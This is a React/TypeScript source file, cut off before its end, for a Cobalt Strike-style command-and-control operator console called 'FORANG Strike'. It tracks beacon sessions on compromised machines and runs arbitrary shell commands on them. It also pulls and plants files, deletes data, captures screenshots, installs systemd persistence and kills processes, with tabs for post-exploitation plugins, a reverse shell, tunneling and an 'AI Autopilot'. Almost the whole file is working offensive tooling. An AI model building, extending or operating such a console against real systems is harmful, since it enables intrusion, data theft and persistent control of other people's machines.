"use client";

// c2-console.tsx — Cobalt Strike-style C2 console (full session features):
//   Session table (external IP/internal IP/hostname/OS/architecture/user/heartbeat/last callback/notes)
//   Select a session → feature tabs: Interact (Beacon Console) / Files (file browser,
//   native download/upload, binary-safe) / Process (processes + kill) / Network (internal scan + netstat)
//   Built-in commands: sleep N (native task) / getuid / ps / clear / help; row actions: Note / Remove (decommission)
import React from "react";

import {
  BotIcon,
  ClockIcon,
  CpuIcon,
  FolderDownIcon,
  FolderIcon,
  FolderPlusIcon,
  FolderUpIcon,
  GlobeIcon,
  InfoIcon,
  NetworkIcon,
  PackageIcon,
  PencilIcon,
  PuzzleIcon,
  RefreshCw,
  ScrollTextIcon,
  SettingsIcon,
  TerminalIcon,
  TerminalSquareIcon,
  TrashIcon,
  XIcon,
  ZapIcon,
} from "lucide-react";

import { Button } from "@/components/ui/button";
import { Dialog, DialogContent, DialogHeader, DialogTitle } from "@/components/ui/dialog";
import { Input } from "@/components/ui/input";
import { Tabs, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { api, openSSE } from "@/lib/api";
import { apiFetch } from "@/lib/api-fetch";

import C2AutopilotPanel from "./c2-autopilot-panel";
import C2GraphPanel from "./c2-graph-panel";
import { AuditPanel, SchedulePanel, SysInfoPanel } from "./c2-panels";
import C2PluginsPanel from "./c2-plugins";
import { C2AgentBuilder, C2ShellPanel } from "./c2-shell-panel";
import C2TunnelPanel from "./c2-tunnel-panel";

interface BeaconRow {
  id: string;
  externalIp?: string;
  internalIp?: string;
  hostname?: string;
  osType?: string;
  arch?: string;
  username?: string;
  interval?: number;
  jitter?: number;
  lastBeacon?: string;
  notes?: string;
  integrityLevel?: string;
}

type Panel =
  | "interact"
  | "files"
  | "process"
  | "network"
  | "plugins"
  | "sysinfo"
  | "schedule"
  | "audit"
  | "graph"
  | "shell"
  | "tunnel"
  | "autopilot";

// useTask dispatches a task and polls until output arrives (600ms polling, 15s default ceiling).
function useTask(beaconId: string) {
  const [busy, setBusy] = React.useState(false);
  const pollRef = React.useRef<ReturnType<typeof setTimeout> | null>(null);
  const timeoutRef = React.useRef<ReturnType<typeof setTimeout> | null>(null);
  const generationRef = React.useRef(0);

  React.useEffect(
    () => () => {
      generationRef.current++;
      if (pollRef.current) clearTimeout(pollRef.current);
      if (timeoutRef.current) clearTimeout(timeoutRef.current);
    },
    [],
  );

  const run = async (
    type: string,
    args: Record<string, unknown>,
    timeoutMS = 15000,
  ): Promise<{ output: string; error?: string }> => {
    const generation = ++generationRef.current;
    if (pollRef.current) clearTimeout(pollRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);
    setBusy(true);

    const isCurrentRun = () => generationRef.current === generation;
    const clearTimers = () => {
      if (pollRef.current) clearTimeout(pollRef.current);
      if (timeoutRef.current) clearTimeout(timeoutRef.current);
      pollRef.current = null;
      timeoutRef.current = null;
    };

    try {
      const r = await api.c2Task(beaconId, type, args);
      if (!isCurrentRun()) return { output: "", error: "Task polling cancelled" };
      const tid = r.data?.task_id;
      if (!tid) throw new Error("No task ID");

      return await new Promise<{ output: string; error?: string }>((resolve) => {
        const settle = (result: { output: string; error?: string }) => {
          if (!isCurrentRun()) return;
          clearTimers();
          setBusy(false);
          resolve(result);
        };

        const poll = async () => {
          if (!isCurrentRun()) return;
          try {
            const t = await api.c2Tasks(beaconId, tid);
            if (!isCurrentRun()) return;
            const arr = t.data || [];
            for (const it of arr) {
              const m = it as Record<string, unknown>;
              const mid = String(m.id ?? m.taskId ?? "");
              if (mid !== "" && mid !== tid) continue;
              const status = String(m.status || "");
              const output = String(m.output || m.result || "");
              if (output || status === "completed" || status === "done") {
                settle({ output, error: String(m.error || "") });
                return;
              }
            }
          } catch {
            // Retry transient polling errors until the overall deadline.
          }
          if (isCurrentRun()) pollRef.current = setTimeout(poll, 600);
        };

        pollRef.current = setTimeout(poll, 400);
        timeoutRef.current = setTimeout(() => {
          settle({ output: "", error: "Timed out waiting for output (affected by beacon heartbeat interval)" });
        }, timeoutMS);
      });
    } catch (e) {
      if (isCurrentRun()) {
        clearTimers();
        setBusy(false);
      }
      return { output: "", error: e instanceof Error ? e.message : String(e) };
    }
  };
  return { busy, exec: (cmd: string) => run("exec", { cmd }), run };
}

function timeAgo(iso?: string): string {
  if (!iso) return "-";
  const timestamp = new Date(iso).getTime();
  if (Number.isNaN(timestamp)) return String(iso).slice(5, 16);
  const seconds = Math.max(0, Math.floor((Date.now() - timestamp) / 1000));
  if (seconds < 60) return `${seconds}s`;
  if (seconds < 3600) return `${Math.floor(seconds / 60)}m`;
  if (seconds < 86400) return `${Math.floor(seconds / 3600)}h`;
  return `${Math.floor(seconds / 86400)}d`;
}

export default function C2Console() {
  const [beacons, setBeacons] = React.useState<BeaconRow[]>([]);
  const [listeners, setListeners] = React.useState<Record<string, unknown>[]>([]);
  const [status, setStatus] = React.useState<{
    url: string;
    token_masked: string;
    reachable: boolean;
    error: string;
  } | null>(null);
  const [sel, setSel] = React.useState<string>("");
  const [panel, setPanel] = React.useState<Panel>("interact");
  const [cfgOpen, setCfgOpen] = React.useState(false);
  const [builderOpen, setBuilderOpen] = React.useState(false);
  const [cfgUrl, setCfgUrl] = React.useState("");
  const [cfgToken, setCfgToken] = React.useState("");

  const load = React.useCallback(async () => {
    try {
      const st = await api.c2Status();
      setStatus({
        url: st.data.url,
        token_masked: st.data.token_masked,
        reachable: st.data.reachable,
        error: st.data.error,
      });
      if (st.data.reachable) {
        const [c, l] = await Promise.all([api.c2Clients(), api.c2Listeners()]);
        setBeacons((c.data || []) as unknown as BeaconRow[]);
        setListeners(l.data || []);
      } else {
        setBeacons([]);
        setListeners([]);
      }
    } catch {
      /* ignore */
    }
  }, []);

  // SSE push in place of 5s polling, plus a 10s fallback refresh
  React.useEffect(() => {
    void load();
    const es = openSSE(`/api/tools/c2/stream`);
    es.addEventListener("sessions", () => load());
    es.addEventListener("graph_update", () => load());
    es.onerror = () => {
      /* the fallback poll covers an SSE drop */
    };
    const fallback = setInterval(load, 10000); // fallback when SSE drops
    return () => {
      es.close();
      clearInterval(fallback);
    };
  }, [load]);

  const saveCfg = async () => {
    try {
      const r = await api.c2SettingsSet({ url: cfgUrl || undefined, token: cfgToken || undefined });
      window.alert(r.ok ? "Saved and connection check succeeded" : `Saved, but connection check failed: ${r.status}`);
      setCfgOpen(false);
      void load();
    } catch (e) {
      window.alert(`Save failed: ${e instanceof Error ? e.message : String(e)}`);
    }
  };

  const editNote = async (b: BeaconRow) => {
    const n = window.prompt(`Note for ${b.hostname ?? b.id}`, b.notes ?? "");
    if (n === null) return;
    await apiFetch(`/tools/c2/clients/${encodeURIComponent(b.id)}/notes`, {
      method: "PUT",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ notes: n }),
    });
    void load();
  };

  const removeBeacon = async (b: BeaconRow) => {
    if (!window.confirm(`Disconnect session ${b.hostname} (${b.id.slice(0, 16)}…)?`)) return;
    await api.c2Remove(b.id);
    setSel("");
    void load();
  };

  const selBeacon = beacons.find((b) => b.id === sel);

  return (
    <div className="flex min-h-[32rem] flex-col overflow-hidden rounded-xl border border-border bg-card text-card-foreground">
      <div className="flex flex-wrap items-center gap-2 border-border border-b bg-muted px-3 py-2 text-sm">
        <span className="flex items-center gap-1.5 font-semibold text-foreground">
          <ZapIcon className="size-4" /> FORANG Strike
        </span>
        <span
          className={`rounded px-1.5 text-[10px] ${status?.reachable ? "bg-green-500/20 text-green-700 dark:text-green-400" : "bg-red-500/20 text-destructive"}`}
        >
          {status?.reachable ? "Team server online" : "Unreachable"}
        </span>
        <span className="font-mono text-[13px] text-muted-foreground">
          {status?.url} · token {status?.token_masked}
        </span>
        <span className="rounded bg-muted px-1.5 text-[10px]">Beacons {beacons.length}</span>
        <span className="rounded bg-muted px-1.5 text-[10px]">Listeners {listeners.length}</span>
        <div className="ml-auto flex gap-1">
          <Button type="button" variant="outline" size="sm" onClick={() => setCfgOpen(!cfgOpen)}>
            <SettingsIcon className="size-3.5" /> Settings
          </Button>
          <Button type="button" variant="outline" size="sm" onClick={() => setBuilderOpen(!builderOpen)}>
            <PackageIcon className="size-3.5" /> Builder
          </Button>
          <Button type="button" variant="outline" size="sm" onClick={() => void load()}>
            <RefreshCw className="size-3.5" /> Refresh
          </Button>
        </div>
      </div>
      <Dialog open={builderOpen} onOpenChange={setBuilderOpen}>
        <DialogContent className="sm:max-w-3xl">
          <DialogHeader>
            <DialogTitle>Agent Builder</DialogTitle>
          </DialogHeader>
          <C2AgentBuilder />
        </DialogContent>
      </Dialog>
      {cfgOpen && (
        <div className="flex flex-wrap items-center gap-2 border-border border-b bg-muted/70 px-3 py-2 text-xs">
          <Input
            className="h-7 w-64 border-input bg-muted font-mono text-[13px] text-foreground"
            placeholder="goc2 admin URL"
            value={cfgUrl}
            onChange={(e) => setCfgUrl(e.target.value)}
          />
          <Input
            className="h-7 w-56 border-input bg-muted font-mono text-[13px] text-foreground"
            type="password"
            placeholder="Admin token (leave blank to keep current)"
            value={cfgToken}
            onChange={(e) => setCfgToken(e.target.value)}
          />
          <Button size="sm" variant="secondary" onClick={saveCfg}>
            Connect
          </Button>
          <span className="text-muted-foreground">Token is stored on the server only</span>
        </div>
      )}

      {/* Session table */}
      <div className="min-h-64 overflow-auto">
        <table className="w-full whitespace-nowrap text-sm [&_td]:px-3 [&_td]:py-2 [&_th]:px-3 [&_th]:py-3 [&_th]:font-medium">
          <thead className="sticky top-0 bg-muted text-muted-foreground">
            <tr className="text-left">
              <th className="px-2 py-1.5">*</th>
              <th>External IP</th>
              <th>Internal IP</th>
              <th>Hostname</th>
              <th>Operating system</th>
              <th>Architecture</th>
              <th>User</th>
              <th className="w-16">Heartbeat</th>
              <th className="w-20">Last callback</th>
              <th>Note</th>
              <th className="w-20">Actions</th>
            </tr>
          </thead>
          <tbody>
            {beacons.length === 0 && (
              <tr>
                <td colSpan={11} className="py-10 text-center text-muted-foreground">
                  {status?.reachable
                    ? "No active sessions — waiting for beacon callback"
                    : "Teamserver unreachable (configure the goc2 connection)"}
                </td>
              </tr>
            )}
            {beacons.map((b) => (
              <tr
                key={b.id}
                className={`cursor-pointer border-border border-b hover:bg-muted/60 ${sel === b.id ? "bg-accent text-foreground" : ""}`}
                onClick={() => setSel(b.id)}
              >
                <td className="px-2 py-1">{sel === b.id ? "▶" : ""}</td>
                <td className="font-mono text-muted-foreground">{b.externalIp || "-"}</td>
                <td className="font-mono">{b.internalIp || "-"}</td>
                <td className="font-semibold text-primary">{b.hostname || "-"}</td>
                <td>
                  {b.osType || "-"}
                  {b.integrityLevel ? ` (${b.integrityLevel})` : ""}
                </td>
                <td>{b.arch || "-"}</td>
                <td className="font-mono">{b.username || "-"}</td>
                <td className="text-muted-foreground">{b.interval ? `${b.interval}s` : "-"}</td>
                <td className="text-muted-foreground">{timeAgo(b.lastBeacon)}</td>
                <td className="truncate text-amber-700 dark:text-amber-300" title={b.notes}>
                  {b.notes || ""}
                </td>
                <td>
                  <span className="flex gap-1.5">
                    <button
                      type="button"
                      title="Note"
                      onClick={(e) => {
                        e.stopPropagation();
                        void editNote(b);
                      }}
                    >
                      <PencilIcon className="size-4 text-muted-foreground hover:text-foreground" />
                    </button>
                    <button
                      type="button"
                      title="Disconnect session"
                      onClick={(e) => {
                        e.stopPropagation();
                        void removeBeacon(b);
                      }}
                    >
                      <TrashIcon className="size-4 text-muted-foreground hover:text-destructive" />
                    </button>
                  </span>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>

      {selBeacon && (
        <SessionPanel
          beacon={selBeacon}
          panel={panel}
          setPanel={setPanel}
          onClose={() => setSel("")}
          onRefresh={() => void load()}
        />
      )}
    </div>
  );
}

// ---------- Session feature panel (the full CS context-menu set) ----------

function SessionPanel({
  beacon,
  panel,
  setPanel,
  onClose,
  onRefresh,
}: {
  beacon: BeaconRow;
  panel: Panel;
  setPanel: (p: Panel) => void;
  onClose: () => void;
  onRefresh: () => void;
}) {
  const tabs: { key: Panel; label: string; icon: React.ReactNode }[] = [
    { key: "interact", label: "Interact", icon: <TerminalIcon className="size-3.5" /> },
    { key: "files", label: "Files", icon: <FolderIcon className="size-3.5" /> },
    { key: "process", label: "Processes", icon: <CpuIcon className="size-3.5" /> },
    { key: "network", label: "Network", icon: <NetworkIcon className="size-3.5" /> },
    { key: "plugins", label: "Post-exploitation plugins", icon: <PuzzleIcon className="size-3.5" /> },
    { key: "sysinfo", label: "System Info", icon: <InfoIcon className="size-3.5" /> },
    { key: "schedule", label: "Scheduled Tasks", icon: <ClockIcon className="size-3.5" /> },
    { key: "audit", label: "Audit Log", icon: <ScrollTextIcon className="size-3.5" /> },
    { key: "graph", label: "Attack Graph", icon: <NetworkIcon className="size-3.5" /> },
    { key: "shell", label: "Reverse Shell", icon: <TerminalSquareIcon className="size-3.5" /> },
    { key: "tunnel", label: "Network Tunneling", icon: <GlobeIcon className="size-3.5" /> },
    { key: "autopilot", label: "AI Autopilot", icon: <BotIcon className="size-3.5" /> },
  ];
  return (
    <div className="flex h-[28rem] min-h-0 flex-col border-border border-t bg-card">
      <div className="flex flex-wrap items-center gap-2 border-b bg-muted/40 px-3 py-2 text-sm">
        <span className="font-semibold text-destructive">{beacon.hostname}</span>
        <span className="text-muted-foreground">{beacon.id.slice(0, 16)}…</span>
        <span className="mx-2 h-3 w-px bg-border" />
        <Tabs
          value={panel}
          onValueChange={(value) => setPanel(value as Panel)}
          className="min-w-0 max-w-full flex-1 overflow-x-auto"
        >
          <TabsList className="h-auto justify-start">
            {tabs.map((t) => (
              <TabsTrigger key={t.key} value={t.key} className="shrink-0 px-2 py-1 text-xs">
                {t.icon}
                {t.label}
              </TabsTrigger>
            ))}
          </TabsList>
        </Tabs>
        <button
          type="button"
          className="ml-auto text-muted-foreground hover:text-destructive"
          aria-label="Close session panel"
          onClick={onClose}
        >
          <XIcon className="size-3.5" />
        </button>
      </div>
      <div className="min-h-0 flex-1 overflow-auto">
        {panel === "interact" && <InteractPanel beacon={beacon} onRefresh={onRefresh} />}
        {panel === "files" && <FilesPanel beacon={beacon} />}
        {panel === "process" && <ProcessPanel beacon={beacon} />}
        {panel === "network" && <NetworkPanel beacon={beacon} />}
        {panel === "plugins" && <C2PluginsPanel beaconId={beacon.id} />}
        {panel === "sysinfo" && <SysInfoPanel beaconId={beacon.id} />}
        {panel === "schedule" && <SchedulePanel beaconId={beacon.id} />}
        {panel === "audit" && <AuditPanel />}
        {panel === "graph" && <C2GraphPanel beaconId={beacon.id} />}
        {panel === "shell" && <C2ShellPanel beaconId={beacon.id} />}
        {panel === "tunnel" && (
          <C2TunnelPanel beaconId={beacon.id} hostname={beacon.hostname ?? ""} internalIP={beacon.internalIp ?? ""} />
        )}
        {panel === "autopilot" && <C2AutopilotPanel beaconId={beacon.id} />}
      </div>
    </div>
  );
}

// ---------- Interact (Beacon Console) ----------

function InteractPanel({ beacon, onRefresh }: { beacon: BeaconRow; onRefresh: () => void }) {
  // Command history persists across tab switches (sessionStorage, per beacon)
  const [out, setOut] = React.useState(() => sessionStorage.getItem(`c2_out_${beacon.id}`) ?? "");
  const [cmd, setCmd] = React.useState("");
  const { busy, exec, run } = useTask(beacon.id);
  const hist = React.useRef<string[]>([]);
  const hidx = React.useRef(-1);
  const outRef = React.useRef<HTMLPreElement>(null);

  React.useEffect(() => {
    if (!out.trim()) {
      setOut(
        `[*] Session ${beacon.hostname} (${beacon.internalIp}) · ${beacon.osType}/${beacon.arch}\n[*] Built-in: sleep N sets the heartbeat | getuid | ps | clear | help; shell/sh prefixes are stripped.\n`,
      );
    }
  }, [beacon.internalIp, out.trim, beacon.osType, beacon.hostname, beacon.arch]); // eslint-disable-line react-hooks/exhaustive-deps
  React.useEffect(() => {
    sessionStorage.setItem(`c2_out_${beacon.id}`, out);
  }, [out, beacon.id]);
  React.useEffect(() => {
    if (outRef.current) outRef.current.scrollTop = outRef.current.scrollHeight;
  }, []);

  const append = (s: string) => setOut((o) => `${o + s}\n`);

  const send = async (raw?: string) => {
    let line = (raw ?? cmd).trim();
    if (!line) return;
    setCmd("");
    if (line === "clear") {
      setOut("");
      return;
    }
    if (line === "help") {
      append(
        "[*] Built-in: sleep N (sets the heartbeat) / getuid / ps / screenshot / persist [name] (systemd persistence) / clear / help. Every other command is dispatched as exec (shell/sh prefixes are stripped).",
      );
      return;
    }
    if (/^sleep\s+\d+(\.\d+)?(\s+\d+(\.\d+)?)?$/i.test(line)) {
      const m = line.match(/^sleep\s+(\d+(?:\.\d+)?)(?:\s+(\d+(?:\.\d+)?))?$/i);
      if (m) {
        append(`beacon> ${line}\n[*] Sent sleep ${m[1]}s (jitter ${m[2] || 0.1}); takes effect on the next callback.`);
        await run("sleep", { interval: parseFloat(m[1]), jitter: m[2] ? parseFloat(m[2]) : 0.1 });
        onRefresh();
      }
      return;
    }
    if (line === "screenshot") {
      append("beacon> screenshot");
      const r = await run("screenshot", {}, 30000);
      if (r.output && r.output.length > 100) {
        append(`[+] Screenshot captured (base64 PNG, ${r.output.length} characters) — opened in a new window`);
        try {
          window.open(`data:image/png;base64,${r.output.trim()}`, "_blank");
        } catch {
          append(`[!] Popup blocked, length: ${r.output.length}`);
        }
      } else append(`[!] ${r.error || "No image (headless environment)"}`);
      return;
    }
    if (line === "persist" || line.startsWith("persist ")) {
      const name = line.split(" ")[1] || "C2Agent";
      append(`beacon> persist ${name}`);
      const r = await run("persist", { name }, 30000);
      append(r.output || `[!] ${r.error || "No output"}`);
      return;
    }
    if (line === "getuid") line = "id";
    if (line === "ps") line = beacon.osType?.toLowerCase().includes("win") ? "tasklist" : "ps aux";
    for (const p of ["shell ", "sh "]) {
      if (line.toLowerCase().startsWith(p)) {
        line = line.slice(p.length);
        break;
      }
    }
    hist.current.push(raw ?? cmd);
    hidx.current = -1;
    append(`beacon> ${line}`);
    const r = await exec(line);
    append(r.output || `[!] ${r.error || "No output"}`);
  };

  return (
    <div className="flex h-full flex-col">
      <pre
        ref={outRef}
        className="min-h-0 flex-1 overflow-auto whitespace-pre-wrap px-3 py-1.5 font-mono text-[13px] text-foreground leading-relaxed"
      >
        {out}
      </pre>
      <div className="flex items-center gap-1 border-border border-t px-3 py-1.5">
        <span className="shrink-0 font-mono text-[13px] text-destructive">beacon&gt;</span>
        <input
          className="flex-1 bg-transparent font-mono text-[13px] text-foreground outline-none placeholder:text-muted-foreground"
          placeholder={busy ? "…" : "shell whoami / sleep 5 (Enter, ↑↓ for history)"}
          value={cmd}
          disabled={busy}
          onChange={(e) => setCmd(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === "Enter") void send();
            if (e.key === "ArrowUp") {
              e.preventDefault();
              const h = hist.current;
              if (!h.length) return;
              hidx.current = hidx.current < 0 ? h.length - 1 : Math.max(0, hidx.current - 1);
              setCmd(h[hidx.current]);
            }
            if (e.key === "ArrowDown") {
              e.preventDefault();
              const h = hist.current;
              if (hidx.current >= 0 && hidx.current < h.length - 1) {
                hidx.current++;
                setCmd(h[hidx.current]);
              } else {
                hidx.current = -1;
                setCmd("");
              }
            }
          }}
        />
        {busy && <span className="animate-pulse text-amber-700 dark:text-amber-400">…</span>}
      </div>
    </div>
  );
}

// ---------- Files (CS file browser: native download/upload) ----------

interface FileEntry {
  perms: string;
  size: string;
  date: string;
  name: string;
  isDir: boolean;
}

function parseLs(text: string): FileEntry[] {
  const entries: FileEntry[] = [];
  for (const line of text.split("\n")) {
    const cl = line.trim();
    if (!cl || cl.startsWith("total")) continue;
    // Three date shapes to tolerate: Oct 31 00:10 / 10月31日 00:10 / 2026-10-31 00:10
    const m = cl.match(
      /^([-dlbcps][rwxst-]{9,})\s+\d+\s+\S+\s+\S+\s+(\d+)\s+(\S+\s+\S+\s+[\d:]+|\d+月\d+日\s+[\d:]+|\d{4}-\d{2}-\d{2}\s+[\d:]+)\s+(.+)$/,
    );
    if (m) {
      const name = m[4].trim().split(" -> ")[0];
      if (name === ".") continue;
      entries.push({ perms: m[1], size: m[2], date: m[3], name, isDir: m[1].startsWith("d") || name === ".." });
    }
  }
  return entries;
}

// parseDirWin parses Windows `dir /A` output (the beacon already converts GBK→UTF-8, so the text is clean).
// Rows look like: 2026/11/08  00:30    <DIR>          .
//         11/08/2026  09:00 PM         6,868,480 beacon.exe
function parseDirWin(text: string): FileEntry[] {
  const entries: FileEntry[] = [];
  for (const line of text.split("\n")) {
    const cl = line.trim();
    if (!cl) continue;
    const m = cl.match(
      /^(\d{4}[/-]\d{2}[/-]\d{2}\s+\d{2}:\d{2}(?:\s*[AP]M)?|\d{1,2}[/-]\d{1,2}[/-]\d{4}\s+\d{1,2}:\d{2}\s*[AP]M)\s+(<DIR>|<JUNCTION>|<SYMLINKD>|[\d,.]+)\s+(.+)$/,
    );
    if (!m) continue;
    const name = m[3].trim().split(" -> ")[0];
    if (!name || name === ".") continue;
    if (/File\(s\)|Dir\(s\)|个文件|个目录|可用字节|bytes free/i.test(name)) continue;
    const isDir = m[2].startsWith("<");
    entries.push({
      perms: isDir ? "<DIR>" : "-",
      size: isDir ? "-" : m[2],
      date: m[1],
      name,
      isDir: isDir || name === "..",
    });
  }
  return entries;
}

function FilesPanel({ beacon }: { beacon: BeaconRow }) {
  const isWin = (beacon.osType ?? "").toLowerCase().includes("win");
  const [cwd, setCwd] = React.useState(isWin ? "C:\\Users\\Public" : "/root");
  const [pathInput, setPathInput] = React.useState(isWin ? "C:\\Users\\Public" : "/root");
  const [entries, setEntries] = React.useState<FileEntry[]>([]);
  const [msg, setMsg] = React.useState("");
  const [raw, setRaw] = React.useState("");
  const { busy, exec, run } = useTask(beacon.id);
  const selRef = React.useRef<FileEntry | null>(null);
  const [selName, setSelName] = React.useState("");

  const jpath = (n: string) => (isWin ? `${cwd.replace(/[\\]+$/, "")}\\${n}` : `${cwd.replace(/\/+$/, "")}/${n}`);
  const parent = (p: string) =>
    isWin
      ? p
          .replace(/[\\]+$/, "")
          .split("\\")
          .slice(0, -1)
          .join("\\") || "C:\\"
      : p.replace(/\/+$/, "").replace(/\/[^/]+$/, "") || "/";

  const ls = React.useCallback(
    async (p?: string) => {
      const dest = p ?? cwd;
      setMsg("");
      const r = await exec(isWin ? `dir /A "${dest}"` : `ls -la ${JSON.stringify(dest)}`);
      if (!r.output) {
        setMsg(`[!] ${r.error || "No output"}`);
        setEntries([]);
        setRaw(r.output);
        return;
      }
      setRaw(r.output);
      const es = isWin ? parseDirWin(r.output) : parseLs(r.output);
      es.sort((a, b) => (b.isDir ? 1 : 0) - (a.isDir ? 1 : 0) || a.name.localeCompare(b.name));
      setEntries(es);
      setCwd(dest);
      setPathInput(dest);
    },
    [cwd, exec, isWin],
  );

  React.useEffect(() => {
    void ls(cwd);
  }, [cwd, ls]);

  const download = async (f: FileEntry) => {
    if (f.isDir) return void setMsg("[!] Directories cannot be downloaded directly (use exec tar to archive first)");
    setMsg("[*] Downloading…");
    const r = await run("download", { path: jpath(f.name) }, 30000);
    if (!r.output) return setMsg(`[!] ${r.error || "Download failed"}`);
    try {
      const bin = atob(r.output.trim());
      const bytes = new Uint8Array(bin.length);
      for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
      const a = document.createElement("a");
      a.href = URL.createObjectURL(new Blob([bytes]));
      a.download = f.name;
      a.click();
      setMsg(`[*] Downloaded ${f.name} (${bytes.length} bytes)`);
    } catch {
      setMsg(`[!] Failed to decode content:${r.output.slice(0, 60)}`);
    }
  };

  const upload = () => {
    const inp = document.createElement("input");
    inp.type = "file";
    inp.onchange = async () => {
      const f = inp.files?.[0];
      if (!f) return;
      const b64 = await new Promise<string>((res) => {
        const fr = new FileReader();
        fr.onload = () => res(String(fr.result).split(",")[1] || "");
        fr.readAsDataURL(f);
      });
      setMsg("[*] Uploading…");
      const r = await run("upload", { path: jpath(f.name), data: b64 }, 60000);
      setMsg(!r.error ? `[*] Uploaded ${f.name}` : `[!] Upload: ${r.error}`);
      await ls(cwd);
    };
    inp.click();
  };

  const del = async (f: FileEntry) => {
    if (!window.confirm(`Delete ${f.name}?`)) return;
    const jp = jpath(f.name);
    let rmCmd = `rm -rf ${JSON.stringify(jp)}`;
    if (isWin) {
      rmCmd = f.isDir ? `rmdir /S /Q "${jp}"` : `del /F /Q "${jp}"`;
    }
    const r = await exec(rmCmd);
    setMsg(r.output || r.error || "[*] Deleted");
    await ls(cwd);
  };

  const mkdir = async () => {
    const n = window.prompt("New directory name");
    if (!n) return;
    await exec(isWin ? `md "${jpath(n)}"` : `mkdir -p ${JSON.stringify(jpath(n))}`);
    await ls(cwd);
  };

  const enter = (f: FileEntry) => {
    if (!f.isDir) return;
    if (f.name === "..") {
      void ls(parent(cwd));
      return;
    }
    void ls(jpath(f.name));
  };

  return (
    <div className="flex h-full flex-col text-[13px]">
      <div className="flex flex-wrap items-center gap-1 border-border border-b px-2 py-1">
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          onClick={() => ls(cwd)}
          disabled={busy}
        >
          <RefreshCw className={`size-4 ${busy ? "animate-spin" : ""}`} /> Refresh
        </button>
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted"
          onClick={upload}
        >
          <FolderUpIcon className="size-3" /> Upload
        </button>
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          disabled={!selName}
          onClick={() => selRef.current && download(selRef.current)}
        >
          <FolderDownIcon className="size-3" /> Download
        </button>
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted"
          onClick={mkdir}
        >
          <FolderPlusIcon className="size-3" /> New folder
        </button>
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          disabled={!selName}
          onClick={() => selRef.current && del(selRef.current)}
        >
          <TrashIcon className="size-3" /> Delete
        </button>
        <span className="mx-1 h-3 w-px bg-muted" />
        <input
          className="min-w-0 flex-1 rounded border border-border bg-muted px-2 py-1 font-mono text-foreground outline-none focus:border-ring"
          value={pathInput}
          onChange={(e) => setPathInput(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === "Enter") void ls(pathInput);
          }}
        />
      </div>
      <div className="min-h-0 flex-1 overflow-auto">
        <table className="w-full">
          <thead className="sticky top-0 bg-card text-muted-foreground">
            <tr className="text-left">
              <th className="px-2 py-1">Name</th>
              <th className="w-28">Size</th>
              <th className="w-40">Modified</th>
              <th className="w-24">Permissions</th>
            </tr>
          </thead>
          <tbody>
            {entries.length === 0 && (
              <tr>
                <td colSpan={4} className="py-4 text-center text-muted-foreground">
                  {busy ? "Loading…" : "Empty (enter a path and press Enter to browse)"}
                </td>
              </tr>
            )}
            {entries.map((f) => (
              <tr
                key={f.name}
                className={`cursor-pointer border-border/60 border-b hover:bg-muted/60 ${selName === f.name ? "bg-accent" : ""}`}
                onClick={() => {
                  selRef.current = f;
                  setSelName(f.name);
                }}
                onDoubleClick={() => enter(f)}
              >
                <td className="px-2 py-0.5 font-mono">
                  {f.isDir ? (
                    <span className="font-semibold text-primary">📁 {f.name}</span>
                  ) : (
                    <span className="text-foreground">📄 {f.name}</span>
                  )}
                </td>
                <td className="text-muted-foreground">{f.isDir ? "-" : f.size}</td>
                <td className="text-muted-foreground">{f.date}</td>
                <td className="font-mono text-muted-foreground">{f.perms}</td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
      {(msg || raw) && (
        <div className="max-h-14 overflow-auto border-border border-t px-2 py-1 font-mono text-[10px] text-muted-foreground">
          {msg || raw.split("\n").slice(0, 2).join("\n")}
        </div>
      )}
    </div>
  );
}

// ---------- Process (processes + kill) ----------

function ProcessPanel({ beacon }: { beacon: BeaconRow }) {
  const [raw, setRaw] = React.useState("");
  const [rows, setRows] = React.useState<{ pid: string; cmd: string }[]>([]);
  const { busy, exec } = useTask(beacon.id);
  const isWin = (beacon.osType ?? "").toLowerCase().includes("win");
  const list = React.useCallback(async () => {
    const r = await exec(isWin ? "tasklist /FO CSV /NH" : "ps aux | head -80");
    setRaw(r.output || r.error || "");
    const es: { pid: string; cmd: string }[] = [];
    if (isWin) {
      // CSV: \"name.exe\",\"1234\",\"Console\",\"1\",\"12,776 K\" (no header row)
      for (const line of (r.output || "").split("\n")) {
        const m = line.match(/^"([^"]+)","(\d+)","[^"]*","\d+","([^"]*)"\s*$/);
        if (m) es.push({ pid: m[2], cmd: `${m[1]}  [mem ${m[3]}]`.slice(0, 90) });
      }
    } else {
      for (const line of (r.output || "").split("\n").slice(1)) {
        const m = line.trim().match(/^\S+\s+(\d+)\s+\S+.*?\s+\S+\s+(.+)$/);
        if (m) es.push({ pid: m[1], cmd: m[2].slice(0, 90) });
      }
    }
    setRows(es);
  }, [exec, isWin]);

  const kill = async (pid: string) => {
    if (!window.confirm(`kill -9 ${pid}?`)) return;
    await exec(isWin ? `taskkill /F /PID ${pid}` : `kill -9 ${pid}`);
    setTimeout(list, 1500);
  };

  React.useEffect(() => {
    void list();
  }, [list]);

  return (
    <div className="flex h-full flex-col text-[13px]">
      <div className="flex items-center gap-2 border-border border-b px-2 py-1">
        <button
          type="button"
          className="flex items-center gap-1 rounded border border-border bg-muted px-2 py-1 hover:bg-muted disabled:opacity-40"
          onClick={list}
          disabled={busy}
        >
          <RefreshCw className={`size-4 ${busy ? "animate-spin" : ""}`} /> {isWin ? "tasklist" : "ps aux (first 80)"}
        </button>
        <span className="text-muted-foreground">
          Inline Kill sends {isWin ? "taskkill /F" : "kill -9"} to the target process
        </span>
      </div>
      <div className="min-h-0 flex-1 overflow-auto">
        <table className="w-full">
